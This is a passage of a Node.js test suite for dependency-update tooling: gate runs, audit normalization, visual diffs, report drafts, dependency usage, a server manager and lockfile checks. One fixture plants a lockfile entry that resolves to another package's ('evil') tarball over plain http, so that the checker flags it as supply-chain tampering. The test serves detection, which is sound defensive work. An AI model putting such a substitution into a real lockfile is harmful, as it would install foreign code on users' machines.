  const nosteps = await run('gate.mjs', ['--config', stepless, '--cwd', repo, '--out', out], repo, gitEnv())
  assert.equal(nosteps.code, 2, nosteps.stderr)
  assert.match(nosteps.stderr, /no "steps" array/)
})

// ---- cooldown-config: dependabot lists at any indentation

test('cooldown-config reads dependabot cooldowns whatever the list indentation', async () => {
  for (const indent of ['', '  ']) {
    const dir = tempDir('dependabot')
    write(path.join(dir, '.github', 'dependabot.yml'), [
      'version: 2',
      'updates:',
      `${indent}- package-ecosystem: npm`,
      `${indent}  directory: /`,
      `${indent}  cooldown:`,
      `${indent}    default-days: 5`,
      `${indent}    semver-major-days: 30`,
      `${indent}- package-ecosystem: github-actions`,
      `${indent}  directory: /`,
      '',
    ].join('\r\n'))
    const r = await run('cooldown-config.mjs', [dir])
    assert.equal(r.code, 0, r.stderr)
    const dep = JSON.parse(r.stdout).sources.filter(s => s.tool === 'dependabot')
    assert.equal(dep.find(s => /npm/.test(s.scope))?.days, 5, `indent "${indent}": ${JSON.stringify(dep)}`)
    assert.equal(dep.find(s => /github-actions/.test(s.scope))?.days, 0, JSON.stringify(dep))
  }
})

// ---- audit-normalize: prereleases and unreadable ranges

test('audit-normalize keeps a prerelease inside the range and an advisory whose range it cannot read', async () => {
  const dir = tempDir('audit-pre')
  write(path.join(dir, 'package.json'), { name: 'demo', dependencies: { alpha: '^1.0.0-rc.1', beta: '^1.0.0' } })
  write(path.join(dir, 'package-lock.json'), npmLock({ dependencies: { alpha: '^1.0.0-rc.1', beta: '^1.0.0' } }, {
    'node_modules/alpha': entry('alpha', '1.0.0-rc.1'),
    'node_modules/beta': entry('beta', '1.0.0'),
  }))
  const raw = write(path.join(dir, 'npm-audit.json'), {
    auditReportVersion: 2,
    vulnerabilities: {
      alpha: { name: 'alpha', severity: 'high', isDirect: true, via: [{ source: 1, name: 'alpha', title: 'a', url: 'https://github.com/advisories/GHSA-aaaa-aaaa-aaaa', severity: 'high', range: '<1.0.1' }], nodes: ['node_modules/alpha'], fixAvailable: true },
      beta: { name: 'beta', severity: 'moderate', isDirect: true, via: [{ source: 2, name: 'beta', title: 'b', url: 'https://github.com/advisories/GHSA-bbbb-bbbb-bbbb', severity: 'moderate', range: 'not a range' }], nodes: ['node_modules/beta'], fixAvailable: false },
    },
  })
  const r = await run('audit-normalize.mjs', ['--dir', dir, '--pm', 'npm', '--input', raw])
  assert.equal(r.code, 0, r.stderr)
  const n = JSON.parse(r.stdout)
  assert.deepEqual(n.findings.map(f => `${f.package}@${f.version}`).sort(), ['alpha@1.0.0-rc.1', 'beta@1.0.0'])
})

// ---- flaky-ab: HEAD is put back whatever happens

test('flaky-ab puts HEAD\'s files back when an install fails', async () => {
  const repo = gateProject()
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', broken: true })
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'broken'])
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0' })
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'fixed'])
  const out = path.join(repo, '..', `${path.basename(repo)}-flaky`)
  const r = await run('flaky-ab.mjs', ['--wt', repo, '--variants', 'base=HEAD~1,after=HEAD', '--out', out, '--cmd', 'node ok.js', '--n', '1', '--rounds', '1', '--files', 'package.json', '--install', 'grep -q broken package.json && exit 1 || exit 0'], repo, gitEnv())
  assert.equal(r.code, 2, r.stdout + r.stderr)
  assert.equal(git(repo, ['status', '--porcelain']), '')
})

// ---- visual-compare: runtime messages counted

test('visual-compare counts a runtime message that appears once more', async () => {
  const dir = tempDir('visual')
  const report = (n, port = 4000) => ({ base: `http://127.0.0.1:${port}`, captures: [{ viewport: 'desktop', route: 'home', console: Array.from({ length: n }, () => ({ type: 'error', text: 'boom', url: `http://127.0.0.1:${port}/app.js` })) }] })
  const a = path.join(dir, 'a'), b = path.join(dir, 'b'), c = path.join(dir, 'c')
  write(path.join(a, 'report.json'), report(1))
  write(path.join(b, 'report.json'), report(1, 5000))
  write(path.join(c, 'report.json'), report(2))
  for (const side of [a, b, c]) shot(side, 'desktop/home.png')
  const same = await run('visual-compare.mjs', [a, b])
  assert.equal(same.code, 0, same.stdout + same.stderr)
  const json = path.join(dir, 'result.json')
  const more = await run('visual-compare.mjs', [a, c, '--json', json])
  assert.equal(more.code, 1, more.stdout + more.stderr)
  const runtime = JSON.parse(fs.readFileSync(json, 'utf8')).runtime.find(x => x.capture === 'desktop/home')
  assert.equal(runtime.status, 'DIFF')
  assert.deepEqual(runtime.added, ['console.error: boom @<origin>/app.js'])
})

// a PNG of one colour, as capture.mjs writes them (RGBA, not interlaced), written into a capture directory
function png(width, height, rgba, depth = 8) {
  const chunk = (type, data) => {
    const body = Buffer.concat([Buffer.from(type, 'ascii'), data]), out = Buffer.alloc(body.length + 8)
    out.writeUInt32BE(data.length, 0); body.copy(out, 4); out.writeUInt32BE(zlib.crc32(body), body.length + 4)
    return out
  }
  const head = Buffer.alloc(13)
  head.writeUInt32BE(width, 0); head.writeUInt32BE(height, 4); head[8] = depth; head[9] = 6
  const row = Buffer.from([0, ...Array.from({ length: width }, () => rgba).flat()])
  return Buffer.concat([Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]), chunk('IHDR', head), chunk('IDAT', zlib.deflateSync(Buffer.concat(Array.from({ length: height }, () => row)))), chunk('IEND', Buffer.alloc(0))])
}

function shot(dir, rel, bytes = png(2, 2, [10, 20, 30, 255])) {
  fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true })
  fs.writeFileSync(path.join(dir, rel), bytes)
}

test('visual-compare never calls identical what it did not compare', async () => {
  const dir = tempDir('visual-none')
  const side = name => { const d = path.join(dir, name); fs.mkdirSync(d); return d }
  const report = captures => ({ base: 'http://127.0.0.1:4000', captures })
  const home = { viewport: 'desktop', route: 'home', ok: true, url: '/', status: 200 }

  // two empty directories, then two reports without a single image, then an image without its report on one side
  const e1 = side('e1'), e2 = side('e2')
  const empty = await run('visual-compare.mjs', [e1, e2])
  assert.equal(empty.code, 2, empty.stdout + empty.stderr)
  assert.match(empty.stderr, /no report\.json/)
  for (const d of [e1, e2]) write(path.join(d, 'report.json'), report([home]))
  const noImage = await run('visual-compare.mjs', [e1, e2])
  assert.equal(noImage.code, 2, noImage.stdout + noImage.stderr)
  assert.match(noImage.stderr, /no image/)
  const r1 = side('r1'), r2 = side('r2')
  write(path.join(r1, 'report.json'), report([home]))
  for (const d of [r1, r2]) shot(d, 'desktop/home.png')
  const noReport = await run('visual-compare.mjs', [r1, r2])
  assert.equal(noReport.code, 2, noReport.stdout + noReport.stderr)
  assert.match(noReport.stderr, /no report\.json/)

  // a capture that failed on both sides was compared on neither
  const f1 = side('f1'), f2 = side('f2')
  for (const d of [f1, f2]) {
    write(path.join(d, 'report.json'), report([home, { viewport: 'desktop', route: 'cart', ok: false, error: 'Timeout 30000ms exceeded' }]))
    shot(d, 'desktop/home.png')
  }
  const json = path.join(dir, 'failed.json')
  const failed = await run('visual-compare.mjs', [f1, f2, '--json', json])
  assert.equal(failed.code, 1, failed.stdout + failed.stderr)
  assert.deepEqual(JSON.parse(fs.readFileSync(json, 'utf8')).runtime.map(x => `${x.capture} ${x.status}`), ['desktop/home IDENTICAL', 'desktop/cart MISSING'])

  // a result file that would be one of the run's own files is refused, and that file left
  const own = path.join(f1, 'report.json')
  for (const named of process.platform === 'win32' ? [own, path.join(dir, 'F1', 'REPORT.JSON')] : [own]) {
    const refused = await run('visual-compare.mjs', [f1, f2, '--json', named])
    assert.equal(refused.code, 2, refused.stdout + refused.stderr)
    assert.match(refused.stderr, /reads or writes otherwise/)
    assert.ok(fs.existsSync(own))
  }

  // a PNG it cannot read is an error, not a regression
  const p1 = side('p1'), p2 = side('p2')
  for (const d of [p1, p2]) { write(path.join(d, 'report.json'), report([home])); shot(d, 'desktop/home.png', png(2, 2, [10, 20, 30, 255], 16)) }
  const deep = await run('visual-compare.mjs', [p1, p2])
  assert.equal(deep.code, 2, deep.stdout + deep.stderr)
  assert.match(deep.stderr, /home\.png: unsupported bit depth 16/)
})

test('visual-compare finds the one changed line of a long text dump', async () => {
  const dir = tempDir('visual-long')
  const a = path.join(dir, 'a'), b = path.join(dir, 'b')
  const lines = Array.from({ length: 30_000 }, (_, i) => `line ${i}`)
  for (const d of [a, b]) {
    write(path.join(d, 'report.json'), { base: 'http://127.0.0.1:4000', captures: [] })
    shot(d, 'desktop/home.png')
    write(path.join(d, 'desktop', 'same.txt'), lines.join('\n') + '\n')
  }
  write(path.join(a, 'desktop', 'home.txt'), lines.join('\n') + '\n')
  write(path.join(b, 'desktop', 'home.txt'), lines.with(15_000, 'changed').join('\n') + '\n')
  const json = path.join(dir, 'result.json')
  const r = await run('visual-compare.mjs', [a, b, '--json', json])
  assert.equal(r.code, 1, r.stdout + r.stderr)
  const dom = JSON.parse(fs.readFileSync(json, 'utf8')).dom
  assert.deepEqual(dom.map(x => `${x.file} ${x.status}`), ['desktop/home.txt DIFF', 'desktop/same.txt IDENTICAL'])
  assert.deepEqual(dom[0].changes.toSorted(), ['+ changed', '- line 15000'])
})

// ---- report-draft: what each artifact says

test('report-draft takes each line from the artifacts: cooldowns, gate, removals, captures, off-registry entries', async () => {
  const art = tempDir('report')
  write(path.join(art, 'cooldown.json'), { strictestDays: 5, sources: [{ tool: 'npm', file: '.npmrc', days: 5 }, { tool: 'renovate', file: 'renovate.json', days: null }] })
  write(path.join(art, 'after', 'gate.json'), { steps: [{ name: 'lint', run: 1, ok: false, exit: 0, warnings: 3, reason: 'new-warnings (1 -> 3)' }, { name: 'test', run: 1, ok: true, exit: 0 }] })
  write(path.join(art, 'dep-usage.json'), { unresolved: [{ name: 'phase3-only', files: ['a.js'] }], unused: [], undeclared: [] })
  write(path.join(art, 'after', 'dep-usage.json'), { unresolved: [{ name: 'phase5-only', files: ['b.js'] }], unused: [], undeclared: [] })
  write(path.join(art, 'R', 'verdict.json'), { lot: 'R', kind: 'R', status: 'abandoned', step: 'gate', reason: 'test red', startedAt: '2026-01-02T00:00:00Z' })
  write(path.join(art, 'R2', 'verdict.json'), { lot: 'R2', kind: 'R', status: 'nothing-to-do', startedAt: '2026-01-03T00:00:00Z' })
  write(path.join(art, 'visual.json'), { images: [{ file: 'home.png', status: 'WITHIN_NOISE' }], dom: [], runtime: [] })
  write(path.join(art, 'shots', 'after', 'report.json'), { routeIssues: [{ code: 'auth-failed', viewport: 'desktop', profile: 'admin' }] })
  write(path.join(art, 'lockdiff.json'), { summary: { critical: 0, high: 0, newNames: 0, added: 0, removed: 0 }, preexistingResolved: [{ pkg: 'tool@1.0.0', code: 'resolved-off-registry', resolved: 'git+ssh://git@github.com/acme/tool.git#0123' }] })
  const out = path.join(art, 'REPORT.draft.md')
  const r = await run('report-draft.mjs', ['--art', art, '--out', out])
  assert.equal(r.code, 0, r.stderr)
  const md = fs.readFileSync(out, 'utf8')
  assert.match(md, /cooldown 5 jours \(config\. du projet : npm `\.npmrc` 5 j\)/)
  assert.match(md, /lint ❌ \(3 warn\.\) : new-warnings \(1 -> 3\), test ✅/)
  assert.match(md, /phase5-only/)
  assert.doesNotMatch(md, /phase3-only/)
  assert.match(md, /Retrait abandonné \(lot R, étape gate\)/)
  assert.doesNotMatch(md, /lot R2/)
  assert.match(md, /❌ 1 écart\(s\) : home\.png WITHIN_NOISE/)
  assert.match(md, /auth-failed desktop admin/)
  assert.match(md, /`tool@1\.0\.0` ← `git\+ssh:\/\/git@github\.com\/acme\/tool\.git#0123`/)
})

test('report-draft calls nothing green that was not measured, and names the fix an npm finding has', async () => {
  const art = tempDir('report-none')
  write(path.join(art, 'flaky-ab', 'flaky-ab.json'), {
    cmd: 'npm test', reference: 'base', variants: { base: { failed: 0, total: 0 }, after: { failed: 0, total: 0 }, slow: { failed: 1, total: 20 } },
    comparisons: [
      { variant: 'after', rate: 0, referenceRate: 0, diff: 0, ci95: [0, 0], pOneSided: 1, verdict: 'no-data' },
      { variant: 'slow', rate: 0.05, referenceRate: 0, diff: 0.05, ci95: [-0.05, 0.15], pOneSided: 0.5, verdict: 'no-evidence' },
    ],
  })
  const finding = (name, patchedVersions, available) => ({ package: name, version: '1.0.0', id: 1, ghsa: `GHSA-${name}`, severity: 'high', paths: [name], patchedVersions, fixAvailable: { available } })
  write(path.join(art, 'audit-before.json'), { count: 0, bySeverity: {}, findings: [] })
  // npm findings carry no patchedVersions; pnpm's name a range, "<0.0.0" when no version fixes
  write(path.join(art, 'audit-after.json'), { count: 4, bySeverity: { high: 4 }, findings: [finding('npm-fixed', null, true), finding('npm-open', null, false), finding('pnpm-fixed', '>=1.1.0', true), finding('pnpm-open', '<0.0.0', false)] })
  write(path.join(art, 'visual.json'), { images: [], dom: [], runtime: [] })
  write(path.join(art, 'build-diff.json'), { preset: null, rows: [{ key: 'app.js', status: 'IDENTICAL' }, { key: 'app.css', status: 'CHANGED' }] })
  const out = path.join(art, 'REPORT.draft.md')
  const r = await run('report-draft.mjs', ['--art', art, '--out', out])
  assert.equal(r.code, 0, r.stderr)
  const md = fs.readFileSync(out, 'utf8')
  assert.match(md, /contre after 0\/0 .*⇒ \*\*rien mesuré — commande à corriger, critère non vert\*\*/)
  assert.match(md, /contre slow 1\/20 .*⇒ \*\*pas de dégradation mise en évidence\*\*/)
  assert.match(md, /GHSA-npm-fixed\*\* .* correctif : disponible /)
  assert.match(md, /GHSA-npm-open\*\* .* correctif : aucun /)
  assert.match(md, /GHSA-pnpm-fixed\*\* .* correctif : >=1\.1\.0 /)
  assert.match(md, /GHSA-pnpm-open\*\* .* correctif : aucun /)
  assert.match(md, /\| Visuel \+ DOM \| ❌ aucune image comparée/)
  assert.match(md, /\| Build \| 1 écart\(s\) sur 2 fichier\(s\)/)

  const typo = await run('report-draft.mjs', ['--art', art, '--wtt', art])
  assert.equal(typo.code, 2, typo.stdout)
  assert.match(typo.stderr, /--wtt: unknown option/)
})

// ---- dep-usage: bins of packages that are not installed

test('dep-usage finds the bin of an undeclared package from the lockfile or the registry, without node_modules', async () => {
  // npm: the lockfile names the bins
  const npmRepo = gateProject()
  write(path.join(npmRepo, 'package.json'), { name: 'demo', version: '1.0.0', scripts: { lint: 'lintx src' }, dependencies: { wrap: '^1.0.0' } })
  write(path.join(npmRepo, 'package-lock.json'), npmLock({ dependencies: { wrap: '^1.0.0' } }, {
    'node_modules/wrap': entry('wrap', '1.0.0', { dependencies: { lintkit: '^2.0.0' } }),
    'node_modules/lintkit': entry('lintkit', '2.0.0', { bin: { lintx: 'bin/lintx.js' } }),
  }))
  git(npmRepo, ['add', '-A'])
  git(npmRepo, ['commit', '-q', '-m', 'deps'])
  serve()
  const npmOut = path.join(npmRepo, '..', `${path.basename(npmRepo)}-du.json`)
  const a = await run('dep-usage.mjs', ['--root', npmRepo, '--json-out', npmOut, '--registry', registry], npmRepo, gitEnv())
  assert.equal(a.code, 0, a.stderr)
  assert.deepEqual(JSON.parse(fs.readFileSync(npmOut, 'utf8')).undeclared.map(u => `${u.name} ${u.bin}`), ['lintkit lintx'])

  // pnpm: the lockfile only says hasBin, the registry's manifest of the locked version names them
  const pnpmRepo = gateProject()
  write(path.join(pnpmRepo, 'package.json'), { name: 'demo', version: '1.0.0', scripts: { lint: 'lintx src' }, dependencies: { wrap: '^1.0.0' } })
  write(path.join(pnpmRepo, 'pnpm-lock.yaml'), [
    "lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    dependencies:', '      wrap:', '        specifier: ^1.0.0', '        version: 1.0.0', '',
    'packages:', '', '  lintkit@2.0.0:', `    resolution: {integrity: ${sri('lintkit', '2.0.0')}}`, '    hasBin: true', '',
    '  wrap@1.0.0:', `    resolution: {integrity: ${sri('wrap', '1.0.0')}}`, '',
    'snapshots:', '', '  lintkit@2.0.0: {}', '', '  wrap@1.0.0:', '    dependencies:', '      lintkit: 2.0.0', '',
  ].join('\n'))
  git(pnpmRepo, ['add', '-A'])
  git(pnpmRepo, ['commit', '-q', '-m', 'deps'])
  // the fake registry serves the version manifest as a document of its own
  serve({ name: 'lintkit/2.0.0', version: '2.0.0', bin: { lintx: 'bin/lintx.js' } })
  const pnpmOut = path.join(pnpmRepo, '..', `${path.basename(pnpmRepo)}-du.json`)
  const b = await run('dep-usage.mjs', ['--root', pnpmRepo, '--json-out', pnpmOut, '--registry', registry], pnpmRepo, gitEnv())
  assert.equal(b.code, 0, b.stderr)
  assert.deepEqual(JSON.parse(fs.readFileSync(pnpmOut, 'utf8')).undeclared.map(u => `${u.name} ${u.bin}`), ['lintkit lintx'])
})

// ---- bot-prs: what it decides without GitHub

test('bot-prs tells bots from people, reads a package.json diff, and dates versions through the given packument reader', async () => {
  const bots = await import(pathToFileURL(path.join(SCRIPTS, 'bot-prs.mjs')).href)
  assert.equal(bots.isBot({ author: { login: 'app/renovate', is_bot: true } }), true)
  assert.equal(bots.isBot({ author: { login: 'dependabot[bot]' } }), true)
  assert.equal(bots.isBot({ author: { login: 'ci-account' }, headRefName: 'renovate/alpha-1.x' }), true)
  assert.equal(bots.isBot({ author: { login: 'alice', is_bot: false }, headRefName: 'fix/deps' }), false)
  assert.equal(bots.verdictOf([{ pkg: 'alpha', version: '1.1.0', ageDays: 30 }], 7, false), 'out of scope: not opened by a dependency bot')
  assert.match(bots.verdictOf([{ pkg: 'alpha', version: '1.2.0', ageDays: 2 }], 7), /^WAIT: alpha@1\.2\.0 \(2d\)/)
  const diff = ['+++ b/package.json', '-  "alpha": "^1.0.0",', '+  "alpha": "^1.1.0",', '-  "packageManager": "pnpm@9.0.0",', '+  "packageManager": "pnpm@9.1.0",', '+  "version": "2.0.0",', '+  "build": "tsc -p ."'].join('\n')
  assert.deepEqual(bots.fromDiff(diff).map(u => `${u.pkg} ${u.from} -> ${u.to}`), ['alpha ^1.0.0 -> ^1.1.0', 'packageManager pnpm@9.0.0 -> pnpm@9.1.0'])
  const asked = []
  const doc = packument('alpha', { '1.0.0': { age: 100 }, '1.1.0': { age: 30 } })
  const age = await bots.ageOf('alpha', '^1.1.0', async name => { asked.push(name); return doc }, NOW)
  assert.equal(age.ageDays, 30)
  assert.deepEqual(asked, ['alpha'])
})

// ---- serve: IPv6, a process killed by a signal, a stale record

test('serve starts a server that listens on ::1 only, and fails fast when its process is killed', { timeout: 120_000 }, async t => {
  const dir = tempDir('serve')
  const servers = path.join(dir, 'servers')
  const v6 = await new Promise(resolve => { const s = http.createServer().once('error', () => resolve(false)).listen(0, '::1', () => s.close(() => resolve(true))) })
  if (v6) {
    write(path.join(dir, 'v6.js'), 'require("http").createServer((q, s) => s.end("ok")).listen(Number(process.env.PORT), "::1")\n')
    const started = await run('serve.mjs', ['start', '--name', 'v6', '--dir', servers, '--cwd', dir, '--cmd', 'node v6.js', '--timeout-s', '30'], dir)
    assert.equal(started.code, 0, started.stderr)
    assert.match(started.stdout, /^http:\/\/\[::1\]:\d+/)
    const stopped = await run('serve.mjs', ['stop', '--name', 'v6', '--dir', servers], dir)
    assert.equal(stopped.code, 0, stopped.stdout + stopped.stderr)
  } else t.diagnostic('no IPv6 loopback: the ::1 case is not run')
  const t0 = Date.now()
  const killed = await run('serve.mjs', ['start', '--name', 'killed', '--dir', servers, '--cwd', dir, '--cmd', 'kill -TERM $$', '--timeout-s', '60'], dir)
  assert.equal(killed.code, 1)
  assert.match(killed.stderr, /process exited/)
  assert.ok(Date.now() - t0 < 30_000, 'failed fast')
})

test('serve stop leaves alone a process that took the port of a server already gone', { timeout: 60_000 }, async () => {
  const dir = tempDir('serve-stale')
  // a finished process: its PID is in the record, but it is gone
  const deadPid = Number(spawnSync(process.execPath, ['-e', 'console.log(process.pid)'], { encoding: 'utf8' }).stdout.trim())
  // another server, not started by serve.mjs, now on the recorded port
  const other = spawn(process.execPath, ['-e', 'const s = require("http").createServer((q, r) => r.end("other")).listen(0, "127.0.0.1", () => console.log(s.address().port))'], { stdio: ['ignore', 'pipe', 'ignore'] })
  try {
    const port = await new Promise(resolve => other.stdout.once('data', d => resolve(Number(String(d).trim()))))
    write(path.join(dir, 'servers', 'old.json'), { name: 'old', pid: deadPid, pidStart: '2000-01-01T00:00:00.0000000Z', port, listenerPids: [String(deadPid)], startedAt: new Date(NOW - DAY).toISOString() })
    const r = await run('serve.mjs', ['stop', '--name', 'old', '--dir', path.join(dir, 'servers')], dir)
    assert.equal(r.code, 0, r.stdout + r.stderr)
    assert.match(r.stdout, /already gone/)
    assert.equal(other.exitCode, null)
    assert.equal(await fetch(`http://127.0.0.1:${port}/`).then(x => x.text()), 'other')
    assert.ok(JSON.parse(fs.readFileSync(path.join(dir, 'servers', 'old.json'), 'utf8')).stoppedAt)
  } finally {
    other.kill()
  }
})

test('serve stops the server already running under a name before it starts another, and refuses a call that names nothing', { timeout: 120_000 }, async () => {
  const dir = tempDir('serve-twice')
  const servers = path.join(dir, 'servers')
  write(path.join(dir, 'app.js'), 'require("http").createServer((q, s) => s.end("ok")).listen(Number(process.env.PORT), "127.0.0.1")\n')
  const start = () => run('serve.mjs', ['start', '--name', 'app', '--dir', servers, '--cwd', dir, '--cmd', 'node app.js', '--timeout-s', '30'], dir)
  const first = await start()
  assert.equal(first.code, 0, first.stderr)
  try {
    const second = await start()
    assert.equal(second.code, 0, second.stderr)
    // the base URL alone on stdout, as the caller reads it; what happened to the first server on stderr
    assert.match(second.stdout, /^http:\/\/127\.0\.0\.1:\d+\n$/)
    assert.match(second.stderr, /app: stopped \(port \d+ free\)/)
    assert.equal(await fetch(second.stdout.trim()).then(x => x.text()), 'ok')
    const stopped = await run('serve.mjs', ['stop-all', '--dir', servers], dir)
    assert.equal(stopped.code, 0, stopped.stdout + stopped.stderr)
    // one record, one server: nothing answers any more on either port
    for (const url of [first.stdout.trim(), second.stdout.trim()]) await assert.rejects(fetch(url), url)
  } finally {
    await run('serve.mjs', ['stop-all', '--dir', servers], dir)
  }

  for (const bad of [['check-port'], ['check-port', 'abc'], ['check-port', '0'], ['stop', '--dir', servers]]) {
    const r = await run('serve.mjs', bad, dir)
    assert.equal(r.code, 2, `${bad.join(' ')}: ${r.stdout}${r.stderr}`)
    assert.match(r.stderr, /^usage: serve\.mjs/)
  }
})

// ---- shared modules (scripts/lib)

test('a flag without a value does not swallow the path after it', async () => {
  const dir = tempDir('args')
  const before = write(path.join(dir, 'before.json'), BEFORE)
  const r = await run('lockfile-diff.mjs', ['--all', before, before, '--format', 'json'])
  assert.equal(r.code, 0, r.stderr)
  assert.equal(JSON.parse(r.stdout).summary.added, 0)
})

test('plan-lots stops when the registry cannot be read, rather than planning without versions', async () => {
  assert.ok(chosen?.pickJson, 'needs the pick-versions test before it')
  const closed = http.createServer()
  await new Promise(resolve => closed.listen(0, '127.0.0.1', resolve))
  const port = closed.address().port
  await new Promise(resolve => closed.close(resolve))
  const r = await run('plan-lots.mjs', [chosen.pickJson, '--registry', `http://127.0.0.1:${port}/`, '--json-out', path.join(tempDir('plan-down'), 'plan.json')], chosen.dir)
  assert.equal(r.code, 1, r.stderr)
  assert.match(r.stderr, /cannot read/)
})

test('commit-msg takes the ages lockfile-diff measured, without asking the registry', async () => {
  serve()
  const dir = tempDir('commit-ages')
  const deps = { dependencies: { alpha: '^1.0.0' } }
  const prev = write(path.join(dir, 'prev.json'), npmLock(deps, { 'node_modules/alpha': entry('alpha', '1.0.0') }))
  const next = write(path.join(dir, 'next.json'), npmLock(deps, { 'node_modules/alpha': entry('alpha', '1.1.0') }))
  const lockdiff = write(path.join(dir, 'lockdiff.json'), { verified: [{ pkg: 'alpha@1.1.0', ageDays: 12.3 }] })
  const r = await run('commit-msg.mjs', ['--prev', prev, '--next', next, '--lot', 'A', '--cooldown-days', '7', '--registry', registry, '--lockdiff', lockdiff, '--lang', 'fr'])
  assert.equal(r.code, 0, r.stderr)
  assert.match(r.stdout, /- alpha 1\.0\.0 → 1\.1\.0 \(12,3 j\)/)
})

test('the package.json writer keeps indentation, CRLF and the final newline', async () => {
  const pj = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'package-json.mjs')).href)
  for (const text of ['{\r\n\t"name": "x",\r\n\t"dependencies": {\r\n\t\t"a": "^1.0.0"\r\n\t}\r\n}\r\n', '{\n    "name": "x"\n}', '{}\n']) {
    assert.equal(pj.stringifyPackageJson(JSON.parse(text), pj.formatOf(text)), text)
  }
})

test('the YAML reader: workspace numbers, lockfile strings, flow collections and comments', async () => {
  const y = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'yaml.mjs')).href)
  assert.deepEqual(y.parseYaml('a: 1440\nb:\n  - x\n  - "y"\nc: {d: 2, e: [f, g]}  # note\n# alone\n\'@s/k@1.0.0\': ~\n'),
    { a: 1440, b: ['x', 'y'], c: { d: 2, e: ['f', 'g'] }, '@s/k@1.0.0': null })
  assert.deepEqual(y.parseYaml("lockfileVersion: '9.0'\nv: 1.0\nlist:\n- 2\n", { numbers: false }), { lockfileVersion: '9.0', v: '1.0', list: ['2'] })
  assert.equal(y.yamlKeyOf("'pkg@>1': 2.0.0"), 'pkg@>1')
})

// ---- lockfile-diff: only the source off the registry is demoted on an unchanged entry

test('lockfile-diff keeps a tarball of another package critical, and plain http on the registry high, even unchanged', async () => {
  const dir = tempDir('unchanged-evil')
  const deps = { dependencies: { alpha: '^1.0.0', beta: '^2.0.0' } }
  const lock = write(path.join(dir, 'lock.json'), npmLock(deps, {
    'node_modules/alpha': entry('alpha', '1.1.0', { resolved: tarball('evil', '1.0.0') }),
    'node_modules/beta': entry('beta', '2.0.0', { resolved: tarball('beta', '2.0.0').replace('https:', 'http:') }),
  }))
  const r = await run('lockfile-diff.mjs', [lock, lock, '--format', 'json'])
  assert.equal(r.code, 3, r.stdout)
  const report = JSON.parse(r.stdout)
  const found = codes(report)
  assert.ok(found.includes('critical resolved-name-version-mismatch alpha@1.1.0'), found.join('\n'))
  assert.ok(found.includes('high resolved-not-https beta@2.0.0'), found.join('\n'))
  assert.deepEqual(report.preexistingResolved, [])
})

// ---- the registry URL: credentials never sent nor shown

test('the registry URL loses its credentials, query and fragment, and no message shows them', async () => {
  const reg = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'registry.mjs')).href)
  assert.equal(reg.registryUrl('https://bob:s3cret@reg.example.com/npm?token=s3cret#s3cret'), 'https://reg.example.com/npm/')
  assert.equal(reg.registryUrl(''), 'https://registry.npmjs.org/')
  assert.throws(() => reg.registryUrl('ftp://bob:s3cret@reg.example.com/'), e => !/s3cret/.test(e.message))
  // a request fetch cannot build is the same on every attempt: thrown at once, without the credentials
  const t0 = Date.now()
  await assert.rejects(reg.getJson(`${registry.replace('http://', 'http://bob:s3cret@')}alpha`, {}, { delayMs: 5000 }), e => /request refused/.test(e.message) && !/s3cret/.test(e.message))
  assert.ok(Date.now() - t0 < 4000, 'not retried')

  // a script given such a registry reads it without the credentials, and never prints them
  serve({ ...packument('alpha', { '1.0.0': { age: 100 }, '1.1.0': { age: 30 } }), refuse: 401 })
  const dir = tempDir('registry-credentials')
  const deps = { dependencies: { alpha: '^1.0.0' } }
  const beforeFile = write(path.join(dir, 'before.json'), npmLock(deps, { 'node_modules/alpha': entry('alpha', '1.0.0', { resolved: undefined }) }))
  const afterFile = write(path.join(dir, 'after.json'), npmLock(deps, { 'node_modules/alpha': entry('alpha', '1.1.0', { resolved: undefined }) }))
  const r = await run('lockfile-diff.mjs', [beforeFile, afterFile, '--verify-registry', '--registry', registry.replace('http://', 'http://bob:s3cret@') + '?token=s3cret', '--format', 'json'])
  assert.equal(r.code, 3, r.stderr)
  assert.doesNotMatch(r.stdout + r.stderr, /s3cret/)
  const unreadable = JSON.parse(r.stdout).findings.find(f => f.code === 'registry-unreadable')
  assert.match(unreadable?.detail ?? '', /HTTP 401 on http:\/\/127\.0\.0\.1:\d+\/alpha/, r.stdout)

  // a registry that is not an http(s) URL is a usage error, not a fall back to npmjs
  const bad = await run('plan-lots.mjs', [path.join(dir, 'pick.json'), '--registry', 'ftp://bob:s3cret@example.com/'])
  assert.equal(bad.code, 2, bad.stderr)
  assert.doesNotMatch(bad.stderr, /s3cret/)
})

// ---- dep-usage: a bin a declared package provides is never blamed on another

test('dep-usage does not ask to declare a package for a bin that a declared package already provides', async () => {
  const repo = gateProject()
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', scripts: { test: 'jest' }, devDependencies: { jest: '^29.0.0' } })
  write(path.join(repo, 'package-lock.json'), npmLock({ devDependencies: { jest: '^29.0.0' } }, {
    'node_modules/jest-cli': entry('jest-cli', '29.0.0', { dev: true, bin: { jest: 'bin/jest.js' } }),
    'node_modules/jest': entry('jest', '29.0.0', { dev: true, dependencies: { 'jest-cli': '^29.0.0' }, bin: { jest: 'bin/jest.js' } }),
  }))
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'deps'])
  serve()
  const out = path.join(repo, '..', `${path.basename(repo)}-du.json`)
  const r = await run('dep-usage.mjs', ['--root', repo, '--json-out', out, '--registry', registry], repo, gitEnv())
  assert.equal(r.code, 0, r.stderr)
  assert.deepEqual(JSON.parse(fs.readFileSync(out, 'utf8')).undeclared, [])
})

test('dep-usage reads a tracked file whose name is not ASCII', async () => {
  const repo = gateProject()
  const deps = { dependencies: { alpha: '^1.0.0', beta: '^1.0.0' } }
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', ...deps })
  write(path.join(repo, 'package-lock.json'), npmLock(deps, { 'node_modules/alpha': localEntry('alpha', '1.0.0'), 'node_modules/beta': localEntry('beta', '1.0.0') }))
  // git ls-files prints this name quoted and escaped unless told otherwise
  write(path.join(repo, 'src', 'café.js'), 'import "alpha"\n')
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'deps'])
